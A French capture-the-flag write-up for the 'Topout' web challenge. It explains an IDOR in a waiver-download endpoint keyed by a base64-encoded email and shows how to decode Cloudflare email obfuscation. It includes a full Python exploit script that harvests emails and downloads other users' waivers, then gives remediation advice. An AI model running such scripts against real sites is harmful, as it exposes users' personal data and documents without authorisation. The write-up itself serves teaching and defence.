---
title: "Hack The Holidays CTF 2026 : Topout (Web, IDOR)"
description: "La décharge signée de n'importe quel membre, à partir de son email encodé en base64."
date: 2026-12-28 20:40:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, idor, broken-access-control, information-disclosure]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / IDOR (email base64) + décodage email Cloudflare |
| **Difficulté** | Medium (100 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{926165b0371259e557871b828b133048}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### IDOR sur le téléchargement d'une décharge, indexée par un email base64

**Présentation.** Topout gère des adhésions de salle d'escalade : réservation de cours, gestion du plan, et surtout une décharge signée (waiver) conservée sur le compte. Un document signé et conservé par utilisateur sent l'IDOR : si je peux télécharger ma décharge, puis-je télécharger celle d'un autre ?

**Reconnaissance.** Après inscription, on examine la fonction de téléchargement de la décharge. Elle se fait via :

```
GET /waiver/download?m=<valeur>
```

où `m` se révèle être l'email de l'utilisateur encodé en base64. Pour `moi@ex.com`, `m = bW9pQGV4LmNvbQ==`. Le serveur ne vérifie pas que cet email correspond à la session courante : il suffit de changer `m` pour télécharger la décharge de n'importe qui. C'est une IDOR paramétrée par un email encodé. Reste à trouver un email intéressant (staff, fondatrice) dont la décharge contiendrait le flag.

**Trouver les emails : décoder le `data-cfemail` Cloudflare.** Les pages de planning `/schedule/101` à `/schedule/105` listent les participants aux cours avec leurs emails obfusqués par Cloudflare (« email address obfuscation ») : au lieu du texte, un attribut `data-cfemail="<hex>"`.

![Emails obfusqués Cloudflare](/assets/img/posts/hack-the-holidays-2026/topout/fig1_cfemail.png){: .shadow .rounded-10 }

Cette obfuscation est triviale à inverser : le premier octet hexadécimal est une clé XOR, et chaque octet suivant est un caractère de l'email XORé avec cette clé.

```python
def cf_decode(h):
    key = int(h[:2], 16)
    return "".join(chr(int(h[i:i+2],16) ^ key) for i in range(2, len(h), 2))
```

En décodant tous les `data-cfemail` des pages de planning, on obtient les emails des participants, dont celui de la fondatrice : `margo@topout.gym` (Marguerite Keller).

**Exploitation : IDOR sur la décharge de la fondatrice.** On encode l'email cible en base64 et on le passe dans `m` :

```
margo@topout.gym  ->  base64  ->  bWFyZ29AdG9wb3V0Lmd5bQ==
GET /waiver/download?m=bWFyZ29AdG9wb3V0Lmd5bQ==
```

Le serveur renvoie sa décharge, qui contient le flag.

![IDOR waiver -> flag](/assets/img/posts/hack-the-holidays-2026/topout/fig2_flag.png){: .shadow .rounded-10 }

**Flag :** `WEBVERSE{926165b0371259e557871b828b133048}`

### Exploit final (script A vers Z)

`exploit.py` parcourt `/schedule/101..105`, décode tous les `data-cfemail`, cible l'email `@topout.gym`, l'encode en base64 et télécharge la décharge via l'IDOR pour en extraire le flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Topout" (Hack The Holiday's 2026, MEDIUM, 100 pts)
---------------------------------------------------------------------------
Salle d'escalade. Le telechargement de la decharge (waiver) se fait via
  GET /waiver/download?m=<base64(email)>
sans verifier que l'email est le NOTRE : c'est une IDOR. Les pages de planning
/schedule/101..105 listent les participants avec leurs emails obfusques par
Cloudflare (data-cfemail). En decodant, on trouve l'email de la fondatrice ;
on l'encode en base64 et on telecharge SA decharge -> le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, base64, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def cf_decode(h):
    """Decode un data-cfemail Cloudflare : 1er octet = cle XOR, puis paires hex."""
    key = int(h[:2], 16)
    return "".join(chr(int(h[i:i+2], 16) ^ key) for i in range(2, len(h), 2))

def main():
    emails = set()
    for cls in range(101, 106):
        html = S.get(f"{BASE}/schedule/{cls}", timeout=20).text
        for h in re.findall(r'data-cfemail="([0-9a-f]+)"', html):
            emails.add(cf_decode(h))
    print("[*] emails decodes :", sorted(emails))

    # cible : fondatrice / staff (domaine @topout.gym)
    targets = [e for e in emails if "topout" in e] or list(emails)
    for email in targets:
        m = base64.b64encode(email.encode()).decode()
        r = S.get(f"{BASE}/waiver/download", params={"m": m}, timeout=20)
        f = re.search(r"WEBVERSE\{[^}]+\}", r.text)
        print(f"[*] waiver {email:<22} (m={m}) -> {'FLAG!' if f else r.status_code}")
        if f:
            print("\n[+] FLAG :", f.group(0)); return
    print("[-] flag non trouve")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** Le téléchargement de la décharge est paramétré par `?m=<base64(email)>` sans contrôle que l'email appartient à l'utilisateur connecté : c'est l'IDOR. Pour trouver une cible, on lit les pages de planning qui listent les participants avec des emails obfusqués par Cloudflare (`data-cfemail`) ; cette obfuscation se décode par un simple XOR et révèle l'email de la fondatrice (`margo@topout.gym`). On encode cet email en base64, on le passe dans `m`, et le serveur nous sert la décharge de la fondatrice, laquelle contient le flag.

**La logique derrière le challenge.** La vulnérabilité principale est une référence directe non sécurisée (IDOR, CWE-639) : l'identifiant de la ressource (l'email encodé) est devinable/énumérable et le serveur ne vérifie pas l'autorisation (le `m` demandé doit correspondre à la session). Encoder l'email en base64 n'est pas une mesure de sécurité, c'est de l'encodage, pas du chiffrement, et donne une fausse impression d'opacité. Le second enseignement concerne le `data-cfemail` : beaucoup croient qu'il « cache » les emails, alors qu'il s'agit d'une obfuscation anti-scraping réversible en une ligne de code, en aucun cas une protection de confidentialité. La chaîne combine donc fuite d'information (emails décodables) et contrôle d'accès cassé (IDOR).

**Comment corriger les failles.** Le téléchargement de la décharge doit être lié à la session : le serveur doit servir uniquement la décharge de l'utilisateur authentifié (ignorer tout `m` fourni, ou vérifier qu'il correspond au compte courant et que celui-ci a le droit). Mieux : utiliser un identifiant opaque et non énumérable (un UUID lié à l'utilisateur) plutôt qu'un email encodé. Il ne faut jamais confondre encodage (base64) et autorisation. Côté fuite d'emails, ne pas exposer d'adresses personnelles dans des pages accessibles (même obfusquées) : le `data-cfemail` n'est pas une protection, il faut ne pas publier ces données du tout pour les visiteurs non habilités.

---

*Challenge résolu par **0xR3v3ng3r***
